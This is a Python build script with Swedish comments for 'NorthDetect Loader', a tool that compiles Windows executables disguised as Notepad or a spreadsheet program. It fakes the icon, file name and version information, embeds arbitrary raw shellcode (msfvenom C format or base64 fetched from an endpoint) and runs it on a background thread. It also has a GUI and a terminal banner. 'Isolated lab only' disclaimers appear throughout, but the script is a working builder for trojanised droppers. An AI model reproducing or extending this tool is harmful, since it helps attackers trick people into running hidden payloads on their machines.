#!/usr/bin/env python3
"""NorthDetect Loader – bygger en loader som visar ett valt programfönster.

Utbildningsverktyg för isolerad labbmiljö. Läs README.md före användning.

    python build_loader.py                                  # fönster att välja i
    python build_loader.py --skin sheet --out dist/Kalkylark.exe
    python build_loader.py --lang sv --help                      # hjälpmenyn på svenska
"""

from __future__ import annotations

import argparse
import hashlib
import os
import re
import shutil
import subprocess
import sys
import tempfile
import textwrap
import threading
from pathlib import Path

__version__ = "0.2.0"

ROOT = Path(__file__).resolve().parent
SRC = ROOT / "src"
DEMO_PAYLOAD = SRC / "payload_demo.h"
PROBE_SOURCE = ROOT / "tests" / "ui_probe.c"

# Verktygets skal: vilka program fönstret kan se ut som.
SKINS = {
    "notes": {
        "label": "Anteckningar",
        "description": "Anteckningar",
        "define": "DECOY_SKIN_NOTES",
    },
    "sheet": {
        "label": "Kalkylark (Office-liknande)",
        "description": "Kalkylark",
        "define": "DECOY_SKIN_SHEET",
    },
}

# Ikonen som följer med varje skal. Windows visar den i fönstret, i Aktivitetsfältet
# och i Utforskaren.
DEFAULT_ICONS = {skin: SRC / "icons" / f"{skin}.ico" for skin in SKINS}

DEFAULT_NAMES = {"notes": "Anteckningar.exe", "sheet": "Kalkylark.exe"}

NAME_PATTERN = re.compile(r"^[A-Za-z0-9][A-Za-z0-9 _-]{0,39}$")
RESERVED_NAMES = {"con", "prn", "aux", "nul", "com1", "com2", "com3", "com4", "com5",
                  "com6", "com7", "com8", "com9", "lpt1", "lpt2", "lpt3", "lpt4", "lpt5",
                  "lpt6", "lpt7", "lpt8", "lpt9"}


class BuildError(Exception):
    """Ett fel som användaren kan rätta till. Meddelandet visas i gränssnittet."""


REFERENCE_WITH_PAYLOAD = ("En referensversion har ingen last. Välj antingen --reference, --payload "
                          "eller --endpoint.")


def compilers() -> tuple[str, str] | None:
    """Söker MinGW-w64 x64. Returnerar (gcc, windres) eller None."""
    for gcc, windres in (("x86_64-w64-mingw32-gcc", "x86_64-w64-mingw32-windres"), ("gcc", "windres")):
        found = shutil.which(gcc), shutil.which(windres)
        if all(found):
            return found
    return None


def write_payload_header(data: bytes, target: Path) -> None:
    """Skriver råa bytes som en C-array, samma format som msfvenom -f c."""
    lines = ["unsigned char payload[] ="]
    for start in range(0, len(data), 16):
        chunk = data[start:start + 16]
        lines.append("\"" + "".join(f"\\x{byte:02x}" for byte in chunk) + "\"")
    target.write_text("\n".join(lines) + ";\n", encoding="ascii")


# Programmanifestet slår på Windows egna tema för knappar, rullistor och tabeller
# och gör texten skarp även när skärmen är inställd på förstorad storlek.
MANIFEST = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity type="win32" name="{name}" version="{numbers}" processorArchitecture="amd64"/>
  <dependency>
    <dependentAssembly>
      <assemblyIdentity type="win32" name="Microsoft.Windows.Common-Controls" version="6.0.0.0" processorArchitecture="amd64" publicKeyToken="6595b64144ccf1df" language="*"/>
    </dependentAssembly>
  </dependency>
  <application xmlns="urn:schemas-microsoft-com:asm.v3">
    <windowsSettings>
      <dpiAware xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">true</dpiAware>
    </windowsSettings>
  </application>
</assembly>
"""


def manifest_text(exe_name: str) -> str:
    """Programmanifestet som en text. Namnet och versionen kommer från programmet."""
    numbers = ".".join((__version__ + ".0.0").split(".")[:4])
    return MANIFEST.format(name=Path(exe_name).stem, numbers=numbers)


def resource_text(skin: str, exe_name: str, icon: bool, reference: bool = False) -> str:
    """Versioninformationen som syns i filens egenskaper i Utforskaren."""
    description = SKINS[skin]["description"]
    icon_line = '1 ICON "app.ico"' if icon else ""
    reference_line = '      VALUE "Comments", "Reference build: no payload"\n' if reference else ""
    numbers = ",".join((__version__ + ".0.0").split(".")[:4])
    return f"""#include <windows.h>
{icon_line}
1 24 "app.manifest"
1 VERSIONINFO
FILEVERSION {numbers}
PRODUCTVERSION {numbers}
FILEOS VOS_NT_WINDOWS32
FILETYPE VFT_APP
BEGIN
  BLOCK "StringFileInfo"
  BEGIN
    BLOCK "040904B0"
    BEGIN
      VALUE "FileDescription", "{description}"
      VALUE "ProductName", "{description}"
      VALUE "FileVersion", "{__version__}"
      VALUE "ProductVersion", "{__version__}"
      VALUE "OriginalFilename", "{exe_name}"
      VALUE "InternalName", "{Path(exe_name).stem}"
{reference_line}    END
  END
  BLOCK "VarFileInfo"
  BEGIN
    VALUE "Translation", 0x409, 1200
  END
END
"""


def _run(command: list[str], folder: Path) -> None:
    result = subprocess.run(command, cwd=folder, capture_output=True, text=True,
                            encoding="utf-8", errors="replace", check=False)
    if result.returncode != 0:
        detail = (result.stderr or result.stdout).strip()[-1500:]
        raise BuildError(f"Kompileringen misslyckades:\n{detail}")


def build(skin: str, output: Path, payload: Path | None = None, icon: Path | None = None,
          reference: bool = False, payload_data: bytes | None = None) -> Path:
    """Bygger exe-filen och returnerar sökvägen till den.

    Utan payload bäddas demolasten från src/payload_demo.h in. Med en lastfil,
    eller med payload_data (lastens bytes, till exempel från en endpoint), bäddas
    bytes in oförändrade. Med reference=True blir det en referensversion: samma
    fönster, men ingen last och ingen lasttråd.
    """
    if skin not in SKINS:
        raise BuildError(f"Okänt skal: {skin}. Välj bland: {', '.join(SKINS)}.")
    stem = output.stem
    if output.suffix.lower() != ".exe" or not NAME_PATTERN.fullmatch(stem) or stem.lower() in RESERVED_NAMES:
        raise BuildError("Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, "
                         "mellanslag, - och _. Det får inte vara ett reserverat namn som CON eller NUL.")
    if reference and (payload is not None or payload_data is not None):
        raise BuildError(REFERENCE_WITH_PAYLOAD)

    tools = compilers()
    if tools is None:
        raise BuildError("Hittar inte MinGW-w64 (gcc och windres). "
                         "Linux (Debian, Ubuntu, Kali): sudo apt install gcc-mingw-w64-x86-64. "
                         "Windows: installera w64devkit eller MSYS2 och lägg dess bin-mapp i PATH.")
    gcc, windres = tools

    files = [("Lastfilen", payload), ("Ikonfilen", icon)]
    if icon is None:
        files.append(("Standardikonen", DEFAULT_ICONS[skin]))
    for label, source in files:
        if source is not None and not source.is_file():
            raise BuildError(f"{label} finns inte: {source}")
    if payload is not None and payload.stat().st_size == 0:
        raise BuildError("Lastfilen är tom.")

    output.parent.mkdir(parents=True, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix="decoy-loader-") as work:
        work = Path(work)
        if not reference:
            data = payload.read_bytes() if payload is not None else payload_data
            if data is None:
                shutil.copyfile(DEMO_PAYLOAD, work / "payload.h")
            else:
                write_payload_header(data, work / "payload.h")
        # Utan egen ikon följer skalets standardikon med.
        shutil.copyfile(icon if icon is not None else DEFAULT_ICONS[skin], work / "app.ico")
        (work / "app.manifest").write_text(manifest_text(output.name), encoding="utf-8")
        (work / "resource.rc").write_text(resource_text(skin, output.name, True, reference), encoding="utf-8")

        _run([windres, "--codepage", "65001", "-O", "coff", "resource.rc", "resource.o"], work)
        defines = [f"-D{SKINS[skin]['define']}", f'-DDECOY_VERSION=L"{__version__}"']
        if reference:
            defines.append("-DDECOY_NO_PAYLOAD")
        _run([gcc, "-O2", "-Wall", "-Wextra", "-s", "-mwindows", *defines,
              "-I", str(work), "-I", str(SRC), str(SRC / "decoy_loader.c"), "resource.o",
              "-o", str(output.resolve()), "-lcomctl32", "-lgdi32"], work)
    return output


def build_probe(output: Path) -> Path:
    """Bygger gränssnittstestet tests/ui_probe.c och returnerar sökvägen till det."""
    if output.suffix.lower() != ".exe" or not NAME_PATTERN.fullmatch(output.stem):
        raise BuildError("Filnamnet måste sluta med .exe och får innehålla bokstäver, siffror, "
                         "mellanslag, - och _.")
    tools = compilers()
    if tools is None:
        raise BuildError("Hittar inte MinGW-w64 (gcc och windres). "
                         "Linux (Debian, Ubuntu, Kali): sudo apt install gcc-mingw-w64-x86-64.")
    output.parent.mkdir(parents=True, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix="decoy-loader-") as work:
        _run([tools[0], "-O2", "-Wall", "-Wextra", "-s", "-municode", str(PROBE_SOURCE),
              "-o", str(output.resolve()), "-lcomctl32", "-luser32", "-lgdi32"], Path(work))
    return output


def gui() -> None:
    """Ett enkelt fönster där man väljer skal, namn och last, och bygger."""
    import tkinter as tk
    from tkinter import filedialog, messagebox, ttk

    label_to_skin = {info["label"]: key for key, info in SKINS.items()}
    window = tk.Tk()
    window.title(f"NorthDetect Loader {__version__}")
    window.resizable(False, False)

    skin_label = tk.StringVar(value=SKINS["notes"]["label"])
    name = tk.StringVar(value=DEFAULT_NAMES["notes"])
    payload = tk.StringVar()
    payload_label = tk.StringVar(value="Demolast (öppnar Kalkylatorn)")
    icon = tk.StringVar()
    status = tk.StringVar(value="Endast för isolerad labbmiljö.")

    frame = ttk.Frame(window, padding=12)
    frame.grid()
    frame.columnconfigure(1, weight=1)

    def on_skin_change(event: object) -> None:
        key = label_to_skin[skin_label.get()]
        if name.get() in DEFAULT_NAMES.values():
            name.set(DEFAULT_NAMES[key])

    ttk.Label(frame, text="Programtyp (skalet)").grid(row=0, column=0, sticky="w", pady=3)
    ttk.Combobox(frame, textvariable=skin_label, values=list(label_to_skin), state="readonly",
                 width=28).grid(row=0, column=1, sticky="w", pady=3)
    frame.bind("<<ComboboxSelected>>", on_skin_change)

    ttk.Label(frame, text="Filnamn").grid(row=1, column=0, sticky="w", pady=3)
    ttk.Entry(frame, textvariable=name, width=30).grid(row=1, column=1, sticky="w", pady=3)

    def choose_payload() -> None:
        chosen = filedialog.askopenfilename(title="Välj lastfil",
                                            filetypes=[("Rå shellcode", "*.bin"), ("Alla filer", "*")])
        if chosen:
            payload.set(chosen)
            payload_label.set(Path(chosen).name)

    def choose_icon() -> None:
        chosen = filedialog.askopenfilename(title="Välj ikon", filetypes=[("Ikon", "*.ico")])
        if chosen:
            icon.set(chosen)

    ttk.Label(frame, text="Last").grid(row=2, column=0, sticky="w", pady=3)
    ttk.Label(frame, textvariable=payload_label).grid(row=2, column=1, sticky="w", pady=3)
    ttk.Button(frame, text="Välj .bin-fil…", command=choose_payload).grid(row=2, column=2, padx=6, pady=3)
    ttk.Label(frame, text="Ikon (valfritt)").grid(row=3, column=0, sticky="w", pady=3)
    ttk.Label(frame, textvariable=icon).grid(row=3, column=1, sticky="w", pady=3)
    ttk.Button(frame, text="Välj .ico-fil…", command=choose_icon).grid(row=3, column=2, padx=6, pady=3)

    def failed(message: str) -> None:
        build_button.state(["!disabled"])
        status.set("Det gick inte att bygga.")
        messagebox.showerror("Det gick inte att bygga", message)

    def finished(result: Path) -> None:
        build_button.state(["!disabled"])
        status.set(f"Klar: {result}")

    def start_build() -> None:
        target = filedialog.asksaveasfilename(title="Spara programmet som", defaultextension=".exe",
                                              initialfile=name.get(), initialdir=str(ROOT))
        if not target:
            return
        chosen = (label_to_skin[skin_label.get()], Path(target),
                  Path(payload.get()) if payload.get() else None,
                  Path(icon.get()) if icon.get() else None)
        build_button.state(["disabled"])
        status.set("Bygger…")

        def work() -> None:
            try:
                result = build(*chosen)
            except BuildError as error:
                window.after(0, failed, str(error))
            else:
                window.after(0, finished, result)

        threading.Thread(target=work, daemon=True).start()

    build_button = ttk.Button(frame, text="Bygg…", command=start_build)
    build_button.grid(row=4, column=0, columnspan=3, sticky="ew", pady=(10, 6))
    ttk.Label(frame, textvariable=status, wraplength=380).grid(row=5, column=0, columnspan=3, sticky="w")

    window.mainloop()


# ---------- Visuell identitet i terminalen: alternativ E, kompassrosen ----------

AUTHOR = "Jennie Söderlund Lärkfors"

# Rollernas färger: äkta RGB där terminalen klarar det, annars 16-färgarskoden.
PALETTE = {"green": ("#2ea043", "32"), "cyan": ("#35d8bc", "36"), "white": ("#eef5ff", "97"),
           "grey": ("#8ba3bb", "90"), "red": ("#ff8f8f", "91")}

# Bannern är 13 rader: kompassrosen till vänster (19 tecken) och namnet till höger.
ROSE = ["       N", "       |", "   \\   |   /", "    \\  |  /", "     \\ | /", "   ---\\|/---",
        "       o", "   ---/|\\---", "     / | \\", "    /  |  \\", "   /   |   \\", "       |",
        "       S"]
NAME = ["", "", "N  O  R  T  H  D  E  T  E  C  T", "",
        "#      ###   ###  ####  ##### ####",
        "#     #   # #   # #   # #     #   #",
        "#     #   # ##### #   # ####  ####",
        "#     #   # #   # #   # #     #  #",
        "#####  ###  #   # ####  ##### #   #", "", "{tagline}", "",
        "v{version} | (c) 2026 " + AUTHOR]
ROSE_COLOUR = {"N": "cyan", "S": "grey", "o": "white"}  # allt annat i rosen är mörkgrönt
NAME_COLOUR = {2: "white", 4: "cyan", 5: "cyan", 6: "cyan", 7: "cyan", 8: "cyan", 10: "grey"}

TEXT = {
    "en": {
        "tagline": "Windows loader - isolated lab only",
        "narrow": "isolated lab only",
        "about": "NorthDetect Loader is a loader for education, security research and lab testing "
                 "with written permission. It builds a harmless demonstration program that opens "
                 "Calculator and nothing else. In an isolated lab, --payload gives a payload of "
                 "your own, and --endpoint fetches one from a REST endpoint that answers with JSON.",
        "skin": "which program the window looks like (default: notes)",
        "out": "path of the program to build (default: the program's name in the current folder)",
        "payload": "raw shellcode in a .bin file, for an isolated lab only. Without it the demo "
                   "payload is used",
        "endpoint": "a REST endpoint (http:// or https://) that answers with JSON, "
                    "{\"payload\": \"<shellcode in base64>\"}. The payload is fetched with requests "
                    "and embedded, for an isolated lab only",
        "icon": ".ico file as the program's icon",
        "reference": "build the reference version: the same window, without payload and shellcode",
        "lang": "language of the help menu and the messages (default: en)",
        "examples": "examples:\n"
                    "  python build_loader.py --skin notes --out dist/Anteckningar.exe   # the notepad\n"
                    "  python build_loader.py --skin sheet --reference --out dist/Kalkylark-reference.exe\n"
                    "  python build_loader.py --payload egen.bin --out dist/Egen.exe   # lab only: a payload of your own\n"
                    "  python build_loader.py --endpoint http://localhost:8000/payload --out Egen.exe   # the payload from a REST endpoint\n"
                    "  python build_loader.py                                          # the window",
        "ok": "[ OK  ]", "info": "[INFO ]", "fail": "[FAIL ]", "endpoint_ok": "Payload from the endpoint",
        "building": "Building", "built": "Built", "file": "File", "size": "Size",
    },
    "sv": {
        "tagline": "Windows-loader - endast isolerad labb",
        "narrow": "endast isolerad labb",
        "about": "NorthDetect Loader är en loader för utbildning, säkerhetsforskning och "
                 "labbtester med skriftligt tillstånd. Den bygger ett ofarligt "
                 "demonstrationsprogram som öppnar Kalkylatorn och gör ingenting annat. I en "
                 "isolerad labb kan --payload ge en egen last, och --endpoint hämta den från en "
                 "REST-endpoint som svarar med JSON.",
        "skin": "vilket program fönstret ska se ut som (standard: notes)",
        "out": "sökväg till programmet som byggs (standard: programmets namn i aktuell mapp)",
        "payload": "rå shellcode i en .bin-fil, endast för isolerad labb. Utan detta används "
                   "demolasten",
        "endpoint": "en REST-endpoint (http:// eller https://) som svarar med JSON, "
                    "{\"payload\": \"<shellcode i base64>\"}. Lasten hämtas med requests och "
                    "bäddas in, endast för isolerad labb",
        "icon": ".ico-fil som programmets ikon",
        "reference": "bygg en referensversion: samma fönster, men utan last och shellcode",
        "lang": "språk i hjälpmenyn och meddelandena (standard: en)",
        "examples": "exempel:\n"
                    "  python build_loader.py --skin notes --out dist/Anteckningar.exe   # anteckningar\n"
                    "  python build_loader.py --skin sheet --reference --out dist/Kalkylark-reference.exe\n"
                    "  python build_loader.py --payload egen.bin --out dist/Egen.exe   # endast labb: en egen last\n"
                    "  python build_loader.py --endpoint http://localhost:8000/payload --out Egen.exe   # lasten från en REST-endpoint\n"
                    "  python build_loader.py                                          # fönstret",
        "ok": "[KLART]", "info": "[INFO ]", "fail": "[FEL  ]", "endpoint_ok": "Last från endpointen",
        "building": "Bygger", "built": "Byggde", "file": "Fil", "size": "Storlek",
    },
}
COLOUR_OF = {"ok": "green", "info": "cyan", "fail": "red"}


def language_of(arguments: list[str]) -> str:
    """Värdet på --lang, läst före argparse så att hjälptexterna får rätt språk.

    Ett värde som inte finns ger 'en'; argparse visar då felet och avslutar med kod 2.
    """
    for index, argument in enumerate(arguments):
        if argument == "--lang" and index + 1 < len(arguments):
            value = arguments[index + 1]
        elif argument.startswith("--lang="):
            value = argument.partition("=")[2]
        else:
            continue
        if value in TEXT:
            return value
    return "en"


def _enable_vt() -> bool:
    """Slår på ANSI-färger i Windows konsol. False om det inte går."""
    import ctypes

    try:
        kernel32 = ctypes.windll.kernel32
        for handle in (-11, -12):  # standardutdata och felutdata
            mode = ctypes.c_uint32()
            if kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
                kernel32.SetConsoleMode(handle, mode.value | 0x0004)  # virtual terminal processing
    except (AttributeError, OSError):
        return False
    return True


def paint_mode() -> str | None:
    """'truecolor', 'basic' eller None.

    None utan terminal (fil, rör, tester), med NO_COLOR eller med TERM=dumb, så att
    omdirigerad utdata aldrig får färgkoder.
    """
    if os.environ.get("NO_COLOR") is not None or os.environ.get("TERM") == "dumb":
        return None
    if not getattr(sys.stdout, "isatty", lambda: False)():
        return None
    if sys.platform == "win32" and not _enable_vt():
        return None
    if sys.platform == "win32" or os.environ.get("COLORTERM") in ("truecolor", "24bit"):
        return "truecolor"
    return "basic"


def paint(text: str, role: str, mode: str | None) -> str:
    """Texten i rollens färg. Utan färgläge lämnas texten som den är."""
    if not mode:
        return text
    rgb, basic = PALETTE[role]
    if mode == "basic":
        return f"\x1b[{basic}m{text}\x1b[0m"
    red, green, blue = (int(rgb[at:at + 2], 16) for at in (1, 3, 5))
    return f"\x1b[38;2;{red};{green};{blue}m{text}\x1b[0m"


def banner(language: str = "en") -> str:
    """Bannern som text: kompassrosen, namnet, taglinen, versionen och upphovspersonen.

    Under 72 tecken terminalbredd blir den en rad, under 50 bara namnet och versionen.
    Omdirigerad utdata räknas som 80 tecken och får ingen färg.
    """
    texts = TEXT[language]
    mode = paint_mode()
    head = paint("NorthDetect Loader ", "white", mode) + paint(f"v{__version__}", "cyan", mode)
    width = shutil.get_terminal_size().columns
    if width < 50:
        return head
    if width < 72:
        return f"{head} | {paint(texts['narrow'], 'grey', mode)}"
    rows = []
    for index, (rose, name) in enumerate(zip(ROSE, NAME)):
        runs = []  # intilliggande tecken i rosen med samma färg samlas
        for char in rose.ljust(19):
            role = ROSE_COLOUR.get(char, "green") if char != " " else ""
            if role and runs and runs[-1][0] == role:
                runs[-1][1] += char
            else:
                runs.append([role, char])
        name = name.format(version=__version__, tagline=texts["tagline"])
        if index == 12:
            version, _, author = name.partition(" | ")
            name = paint(version, "cyan", mode) + " | " + paint(author, "green", mode)
        elif name:
            name = paint(name, NAME_COLOUR.get(index, "white"), mode)
        rows.append("".join(text if not role else paint(text, role, mode)
                            for role, text in runs) + name)
    return "\n".join(row.rstrip() for row in rows)


def help_text(language: str = "en") -> str:
    """Beskrivningen i hjälpmenyn: bannern och de två meningarna om verktyget."""
    width = shutil.get_terminal_size().columns - 2
    return banner(language) + "\n\n" + textwrap.fill(TEXT[language]["about"], width)


class MenuFormatter(argparse.HelpFormatter):
    """Hjälpmeny som behåller bannerns och exempelens rader som de är skrivna."""

    def _fill_text(self, text: str, width: int, indent: str) -> str:
        return "\n\n".join(indent + paragraph for paragraph in text.split("\n\n"))


def report(kind: str, message: str, language: str = "en") -> None:
    """Skriver en statusrad: [INFO ], [ OK  ] eller [FAIL ] på språket från --lang.

    Fel går till felutdata, allt annat till standardutdata.
    """
    label = paint(TEXT[language][kind], COLOUR_OF[kind], paint_mode())
    print(f"{label} {message}", file=sys.stderr if kind == "fail" else sys.stdout)


def report_failure(error: BuildError, language: str = "en") -> None:
    """Skriver ett byggfel: första raden med [FAIL ] framför sig, resten av texten efteråt."""
    first, *rest = str(error).splitlines()
    report("fail", first, language)
    for line in rest:
        print(line, file=sys.stderr)


def report_built(path: Path, language: str = "en") -> None:
    """Skriver att filen är byggd, och fil, storlek och SHA-256 på varsin rad."""
    texts = TEXT[language]
    report("ok", f"{texts['built']} {path}", language)
    values = ((texts["file"], str(path)), (texts["size"], f"{path.stat().st_size} bytes"),
              ("SHA-256", hashlib.sha256(path.read_bytes()).hexdigest()))
    for label, value in values:
        print(f"{label:<9}{value}")


ENDPOINT_KEY = "payload"             # fältet med lasten i endpointens JSON, i base64
ENDPOINT_LIMIT = 16 * 1024 * 1024    # största tillåtna svar från en endpoint, i bytes


def demo_payload_bytes() -> bytes:
    """Demolastens bytes, lästa ur src/payload_demo.h som C läser strängen."""
    return bytes(int(value, 16) for value in re.findall(r"\\x([0-9a-f]{2})", DEMO_PAYLOAD.read_text()))


def endpoint_payload(url: str) -> bytes:
    """Lasten från en REST-endpoint: GET med requests, JSON, fältet `payload` i base64.

    Detta är verktygets enda nätverkstrafik, och bara med --endpoint. Det byggda
    programmet blir detsamma som med --payload: det öppnar ingen anslutning.
    """
    try:
        import base64  # importeras här, som requests: utan --endpoint behövs inget av dem
        import requests
    except ImportError as error:
        raise BuildError("Python-paketet requests saknas. Installera det med: pip install requests") from error

    if not url.lower().startswith(("http://", "https://")):
        raise BuildError("Endpointen måste börja med http:// eller https://: " + url)
    try:
        answer = requests.get(url, timeout=10)
    except requests.exceptions.RequestException as error:
        raise BuildError(f"Endpointen kunde inte nås: {url} ({type(error).__name__})") from error
    if answer.status_code != 200:
        raise BuildError(f"Endpointen svarade med status {answer.status_code}: {url}")
    if len(answer.content) > ENDPOINT_LIMIT:
        raise BuildError(f"Svaret från endpointen är större än {ENDPOINT_LIMIT // (1024 * 1024)} MiB.")
    try:
        document = answer.json()
    except ValueError as error:
        raise BuildError(f"Endpointen returnerade ingen JSON: {url}") from error
    value = document.get(ENDPOINT_KEY) if isinstance(document, dict) else None
    if not isinstance(value, str):
        raise BuildError(f'JSON från endpointen saknar fältet "{ENDPOINT_KEY}" med lasten som en sträng.')
    try:
        data = base64.b64decode(value, validate=True)
    except ValueError as error:  # binascii.Error är en underklass till ValueError
        raise BuildError(f'Fältet "{ENDPOINT_KEY}" är inte base64.') from error
    if not data:
        raise BuildError(f"Lasten från endpointen är tom: {url}")
    return data


def main(argv: list[str] | None = None) -> int:
    arguments = list(sys.argv[1:]) if argv is None else argv
    language = language_of(arguments)
    texts = TEXT[language]
    if not arguments:
        print(banner(language))
        try:
            gui()
        except Exception as error:  # tkinter saknas eller ingen skärm
            report("fail", "fönstret kunde inte öppnas. Använd kommandoraden, till exempel: "
                           f"python build_loader.py --help ({error})", "sv")
            return 2
        return 0

    # I hjälpmenyn står bannern under användningsraden; --version ska vara bara sin egen rad.
    if "--version" not in arguments and not {"-h", "--help"} & set(arguments):
        print(banner(language))
    parser = argparse.ArgumentParser(prog=Path(__file__).name, description=help_text(language),
                                     formatter_class=MenuFormatter, epilog=texts["examples"])
    parser.add_argument("--skin", choices=list(SKINS), default="notes", help=texts["skin"])
    parser.add_argument("--out", help=texts["out"])
    parser.add_argument("--payload", help=texts["payload"])
    parser.add_argument("--endpoint", help=texts["endpoint"])
    parser.add_argument("--icon", help=texts["icon"])
    parser.add_argument("--reference", action="store_true", help=texts["reference"])
    parser.add_argument("--lang", choices=list(TEXT), default="en", help=texts["lang"])
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    args = parser.parse_args(arguments)

    try:
        if args.endpoint and args.payload:  # kontrollerna kommer före hämtningen
            raise BuildError("Välj antingen --payload eller --endpoint.")
        if args.endpoint and args.reference:
            raise BuildError(REFERENCE_WITH_PAYLOAD)
        payload_data = endpoint_payload(args.endpoint) if args.endpoint else None
        if payload_data is not None:
            report("ok", f"{texts['endpoint_ok']} {args.endpoint}: {len(payload_data)} bytes", language)
        default = DEFAULT_NAMES[args.skin]
        if args.reference:
            default = f"{Path(default).stem}-reference.exe"
        output = Path(args.out or default)
        report("info", f"{texts['building']} {output}", language)
        build(args.skin, output, Path(args.payload) if args.payload else None,
              Path(args.icon) if args.icon else None, reference=args.reference,
              payload_data=payload_data)
    except BuildError as error:
        report_failure(error, language)
        return 2
    report_built(output, language)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
